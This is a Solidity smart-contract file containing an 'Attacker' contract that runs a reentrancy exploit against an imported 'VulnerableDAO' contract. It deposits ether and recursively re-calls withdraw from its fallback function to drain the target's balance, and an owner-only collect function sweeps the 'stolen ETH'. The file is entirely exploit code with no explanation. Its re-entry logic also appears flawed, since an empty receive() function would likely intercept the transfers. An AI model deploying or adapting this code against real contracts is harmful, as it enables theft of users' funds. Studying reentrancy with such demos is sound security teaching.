// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./VulnerableDAO_Contract.sol";

contract Attacker {
    VulnerableDAO public vulnerable;
    address public owner;
    uint256 public count;

    constructor(address _vulnerable) {
        vulnerable = VulnerableDAO(_vulnerable);
        owner = msg.sender;
    }

    // Step 1: Deposit ETH and start attack
    function attack() external payable {
        require(msg.value >= 1 ether, "Need ETH");
        vulnerable.deposit{value: 1 ether}();
        vulnerable.withdraw(1 ether);
    }

    // Fallback triggers during reentrancy
    fallback() external payable {
        if (address(vulnerable).balance >= 1 ether && count < 5) {
            count++;
            vulnerable.withdraw(1 ether);
        }
    }

    // Withdraw stolen ETH
    function collect() external {
        require(msg.sender == owner, "Only owner");
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable {}
}
